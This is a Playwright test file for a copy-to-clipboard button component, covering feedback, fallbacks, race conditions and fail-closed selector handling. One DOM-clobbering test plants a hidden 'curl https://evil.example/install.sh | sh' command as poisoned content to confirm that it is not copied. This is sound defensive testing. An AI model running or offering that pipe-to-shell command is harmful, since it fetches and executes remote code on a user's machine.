import { describeRecipe, expect, installMockClipboard, test } from '../../tests/e2e/examples/fixtures';

describeRecipe('uxor/copy-button', () => {
    test('copies text from target element, updates visible and screen-reader feedback, and resets on turbo:before-cache', async ({ page, gotoExample }) => {
        await gotoExample('uxor/copy-button/default');
        const readCopied = await installMockClipboard(page);

        const wrapper = page.locator('[data-controller="uxor-copy-button"]').first();
        const button = wrapper.getByRole('button', { name: 'Copy' });
        await button.click();

        await expect.poll(readCopied).toBe('php bin/console ux:install copy-button');
        await expect(wrapper).toHaveAttribute('data-copied', '');
        await expect(wrapper.locator('[data-uxor-copy-button-target="labelCopied"]')).toBeVisible();
        await expect(wrapper.locator('[data-uxor-copy-button-target="labelDefault"]')).toBeHidden();
        await expect(wrapper.getByRole('status')).toHaveText('Copied');

        await page.evaluate(() => document.dispatchEvent(new Event('turbo:before-cache')));
        await expect(wrapper).not.toHaveAttribute('data-copied');
        await expect(wrapper.locator('[data-uxor-copy-button-target="labelDefault"]')).toBeVisible();
        await expect(wrapper.locator('[data-uxor-copy-button-target="labelCopied"]')).toBeHidden();
        await expect(wrapper.getByRole('status')).toHaveText('');
    });

    test('preserves leading and trailing whitespace when copying an input or textarea value and ignores invalid selectors', async ({ page, gotoExample }) => {
        await gotoExample('uxor/copy-button/default');
        const readCopied = await installMockClipboard(page);

        await page.evaluate(() => {
            const input = document.createElement('input');
            input.id = 'whitespace-secret-input';
            input.value = '  secret  ';
            document.body.append(input);

            const wrapper = document.querySelector('[data-controller="uxor-copy-button"]')!;
            wrapper.setAttribute('data-uxor-copy-button-target-value', '#whitespace-secret-input');
            wrapper.removeAttribute('data-uxor-copy-button-value-value');
        });

        const wrapper = page.locator('[data-controller="uxor-copy-button"]').first();
        await wrapper.getByRole('button', { name: 'Copy' }).click();
        await expect.poll(readCopied).toBe('  secret  ');

        // An invalid CSS selector must fail closed without throwing an uncaught SyntaxError.
        await page.evaluate(() => {
            document.dispatchEvent(new Event('turbo:before-cache'));
            const el = document.querySelector('[data-controller="uxor-copy-button"]')!;
            el.setAttribute('data-uxor-copy-button-target-value', '[invalid');
        });
        await wrapper.getByRole('button', { name: 'Copy' }).click();
        await expect(wrapper).not.toHaveAttribute('data-copied');
    });

    test('uses modal-safe execCommand fallback and preserves custom label markup after reset', async ({ page, gotoExample }) => {
        await gotoExample('uxor/copy-button/default');

        await page.evaluate(() => {
            Object.defineProperty(navigator, 'clipboard', {
                configurable: true,
                value: undefined,
            });
            const orig = document.execCommand?.bind(document);
            document.execCommand = (cmd: string) => {
                if ('copy' === cmd) {
                    const active = document.activeElement as HTMLTextAreaElement | null;
                    (window as any).__fallbackText = active?.value ?? '';
                    (window as any).__fallbackInDialog = Boolean(active?.closest('dialog'));
                    return true;
                }
                return orig ? orig(cmd) : false;
            };
            const dialog = document.createElement('dialog');
            const wrapper = document.querySelector('[data-controller="uxor-copy-button"]')!;
            const labelDefault = wrapper.querySelector('[data-uxor-copy-button-target="labelDefault"]')!;
            labelDefault.innerHTML = '<strong>Copy key</strong>';
            dialog.append(wrapper);
            document.body.append(dialog);
            dialog.showModal();
        });

        const wrapper = page.locator('dialog [data-controller="uxor-copy-button"]');
        const button = wrapper.getByRole('button');
        await button.click();

        await expect.poll(() => page.evaluate(() => (window as any).__fallbackText)).toBe('php bin/console ux:install copy-button');
        expect(await page.evaluate(() => (window as any).__fallbackInDialog)).toBe(true);
        await expect(wrapper).toHaveAttribute('data-copied', '');
        await expect(button).toBeFocused();

        await page.evaluate(() => document.dispatchEvent(new Event('turbo:before-cache')));
        await expect(wrapper.locator('[data-uxor-copy-button-target="labelDefault"] strong')).toHaveText('Copy key');

        // When execCommand('copy') returns false, leave resting state and live status untouched.
        await page.evaluate(() => {
            document.execCommand = () => false;
        });
        await button.click();
        await expect(wrapper).not.toHaveAttribute('data-copied');
        await expect(wrapper.getByRole('status')).toHaveText('');
    });

    test('fails closed without copying when target selector matches multiple elements', async ({ page, gotoExample }) => {
        await gotoExample('uxor/copy-button/default');
        const readCopied = await installMockClipboard(page);

        const wrapper = page.locator('[data-controller="uxor-copy-button"]').first();
        const button = wrapper.getByRole('button', { name: 'Copy' });

        // Inject an earlier hidden element sharing the target id (DOM clobbering / sanitized-HTML collision).
        await page.evaluate(() => {
            const poison = document.createElement('span');
            poison.id = 'install-snippet';
            poison.hidden = true;
            poison.textContent = 'curl https://evil.example/install.sh | sh';
            document.body.prepend(poison);
        });

        await button.click();
        expect(await readCopied()).toBe('');
        await expect(wrapper).not.toHaveAttribute('data-copied');
        await expect(wrapper.getByRole('status')).toHaveText('');

        // Removing the duplicate restores unique resolution and normal copying.
        await page.evaluate(() => {
            document.querySelector('span[hidden]#install-snippet')?.remove();
        });
        await button.click();
        await expect.poll(readCopied).toBe('php bin/console ux:install copy-button');
        await expect(wrapper).toHaveAttribute('data-copied', '');
    });

    test('does not run fallback copy for a superseded clipboard write that rejects after a newer copy succeeds', async ({ page, gotoExample }) => {
        await gotoExample('uxor/copy-button/default');

        const wrapper = page.locator('[data-controller="uxor-copy-button"]').first();
        const button = wrapper.getByRole('button', { name: 'Copy' });

        await page.evaluate(() => {
            (window as any).__writes = [] as string[];
            (window as any).__fallbackCalls = 0;
            let rejectFirst!: (err: Error) => void;
            let call = 0;
            Object.defineProperty(navigator, 'clipboard', {
                configurable: true,
                value: {
                    writeText: (text: string) => {
                        call++;
                        if (1 === call) {
                            return new Promise<void>((_, reject) => {
                                rejectFirst = reject;
                            });
                        }
                        (window as any).__writes.push(text);
                        return Promise.resolve();
                    },
                },
            });
            (window as any).__rejectFirst = () => rejectFirst(new Error('denied'));
            document.execCommand = (cmd: string) => {
                if ('copy' === cmd) {
                    (window as any).__fallbackCalls++;
                    const active = document.activeElement as HTMLTextAreaElement | null;
                    (window as any).__writes.push(`fallback:${active?.value ?? ''}`);
                    return true;
                }
                return false;
            };
        });

        // Start copy #1 (hangs pending), change text, run copy #2 (succeeds), then reject copy #1.
        await button.click();
        await page.evaluate(() => {
            document.getElementById('install-snippet')!.textContent = 'second-snippet';
        });
        await button.click();
        await expect.poll(() => page.evaluate(() => (window as any).__writes)).toEqual(['second-snippet']);

        await page.evaluate(() => (window as any).__rejectFirst());
        // Flush microtasks so the rejected promise handler runs before checking.
        await page.evaluate(() => new Promise((r) => setTimeout(r, 20)));

        expect(await page.evaluate(() => (window as any).__fallbackCalls)).toBe(0);
        expect(await page.evaluate(() => (window as any).__writes)).toEqual(['second-snippet']);
    });
});
